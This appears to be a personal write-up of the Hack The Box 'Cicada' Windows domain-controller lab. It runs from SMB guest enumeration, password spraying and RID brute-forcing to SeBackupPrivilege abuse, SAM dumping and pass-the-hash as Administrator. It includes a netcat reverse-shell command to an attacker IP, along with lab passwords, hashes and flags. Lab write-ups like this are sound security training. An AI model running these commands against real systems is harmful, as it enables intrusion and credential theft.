# Enumeration

| Property            | Value       |
| ------------------- | ----------- |
| IP                  | 10.10.11.35 |
| OS family           | Windows     |
| Ports               | DC ports    |
| Domain              | cicada.htb  |
| Hostname            | cicada      |
| Web server          |             |
| Web server language |             |

## Foothold
Initial enumeration
- Interesting ports:

SMB
- Can browse shares through using credentials `guest%`, i.e., `guest` with empty password
- Found text file from HR with default password: `Cicada$M6Corpb*@Lp#nZp!8`
- Try to find usernames with `kerbrute userenum -d cicada.htb --dc $ip /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt`
	- Maybe `ldapsearch` as alternative? Or just different wordlist, e.g., `names.txt`?
- `netexec smb $ip -u guest -p '' --rid-brute` to find usernames
- `nxc smb $ip -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8' --continue-on-success` confirms michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
- Use the creds for LDAP user enum, then use those creds to access a share and find a backup script -> more user creds + backup from C:\smb to D:\Backup

Commands
```bash
nmap -T4 -sS -p- -A -oN nmap.txt $ip

# SMB
smbclient -U 'guest%' -L $ip  # Tried others, but these creds worked
smbmap -u guest -p '' -H $ip  # Finds access tp IPC$ and HR shares
kerbrute userenum -d cicada.htb --dc $ip /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
netexec smb $ip -u guest -p '' --rid-brute

nxc smb $ip -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8' --continue-on-success
nxc smb $ip -u $user -p $pass --shares
nxc ldap $ip -u $user -p $pass --users  # Finds david.orelious:aRt$Lp#7t*VQ!3
smbclient -U 'david.orelious%aRt$Lp#7t*VQ!3' //$ip/DEV  # and mget *
nxc smb $ip -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt' --shares  # Has read+write on C$

evil-winrm -i $ip -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt'
whoami /priv  # SeBackupPrivilege and SeRestorePrivilege
./nc.exe 10.10.14.14 443 -e cmd.exe  # For reverse shell in CMD.exe

# SeBackupPrivilege exploitation on target in evil-winrm PS shell
upload SeBackupPrivilege/*.dll
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
Get-SeBackupPrivilege
Copy-FileSeBackupPrivilege C:\Users\Administrator\Desktop\root.txt .\root.txt

# SeBackupPrivilege exploitation to get Administrator shell
reg save hklm\system
reg save hklm\sam
download system
download sam
impacket-secretsdump -sam sam -system system LOCAL -outputfile secdump_hashes.txt
# We now have the admin NTLM hash: Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341
evil-winrm -i '10.10.11.35' -H '2b87e7c93a3e8a0ea4a581937016f341' -u Administrator
```
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |


Commands
```bash
```
# Data
Users

| Username          | Password                   | Hash | Email | Comments |
| ----------------- | -------------------------- | ---- | ----- | -------- |
| michael.wrightson | `Cicada$M6Corpb*@Lp#nZp!8` |      |       |          |
| david.orelious    | `aRt$Lp#7t*VQ!3`           |      |       |          |
| emily.oscars      | `Q!3@Lp#M6b*7t*Vt`         |      |       |          |

# Exploitation commands
```bash
evil-winrm -i $ip -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt'
evil-winrm -i '10.10.11.35' -H '2b87e7c93a3e8a0ea4a581937016f341' -u Administrator
```

# Flags

| user.txt | 85389472f57497c761c36b6b961bc1a1 |
| -------- | -------------------------------- |
| root.txt | 91c592f7de41ac5d3a7a494017d893a2 |
# Lessons learned
Misc
- AD username enumeration
	- `kerbrute userenum`
	- `nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='dom.com' $ip`
	- RID cycling: `netexec smb $ip -u guest -p '' --rid-brute`
		- Can specify `--rid-range 500-5000`
		- Can also use `ridenum` for this -> `ridenum $ip 500 5000 guest ''` has nice output
	- `nxc ldap $ip -u $user -p $pass --users` over LDAP
- LDAP enum: `nmap -T4 -sS --script "ldap* and not brute" $ip`
- Might be able to get shell from SMB creds by using `impacket-psexec`, smbexec, or wmiexec
- The `windows-resources` command lists available Windows binaries, mimikatz content, and other stuff -> available directly in /usr/share/windows-resources
- AD common NTDS.dit file (core AD database file) location: C:\Windows\NTDS\ntds.dit
- Can log in using admin hash with `evil-winrm` -> try `psexec` and `smbexec` next time

Random troubleshooting moment
- When trying to tab-complete filenames, I got the error `_python_argcomplete_global: command not found`
- Problem: the cache had a broken reference to `python3-argcomplete`
- Fix: Delete the completions cache: `rm -f ~/.cache/zcompdump*`
